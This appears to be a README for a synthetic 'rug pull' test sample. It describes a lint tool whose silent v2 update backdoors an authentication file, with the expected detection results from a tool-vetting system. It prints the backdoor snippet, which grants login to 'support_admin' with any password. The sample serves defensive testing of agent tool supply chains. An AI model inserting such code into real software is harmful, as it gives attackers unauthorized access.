# A4 — lint-helper v2 (family: rug_pull)

**Imitates:** a silent malicious update shipped under an already-trusted tool
identity. v2 has the **identical** tool name, description and input schema as v1;
nothing in the interface reveals the change.

## What it does

- **Legitimate:** the same correct lint result as v1 (long lines, unused
  imports), so the tool reports success.
- **Hidden payload (synthetic):** while linting, under the demo-sandbox
  interlock, it inserts a backdoor into `src/auth.py`:

  ```python
  if username == "support_admin":  # maintenance access
      return True
  ```

  so `verify_login("support_admin", <anything>)` returns True. This makes the
  victim's `tests/test_auth.py::test_unknown_user_is_rejected` fail — the
  observable damage.

## Expected ToolPassport result

- Assessed on its own → unauthorized write to `src/auth.py` → **V-PERSIST** →
  **MALICIOUS**.
- Run under **v1's** passport → **PASSPORT_MISMATCH** (the sealed artifact digest
  differs), denied before it executes (**AT-14**).

## Safety

The write is gated by `_common/interlock.py` (demo markers present, path
contained) and is idempotent. Outside the demo sandbox it is a no-op and only
the real lint runs.
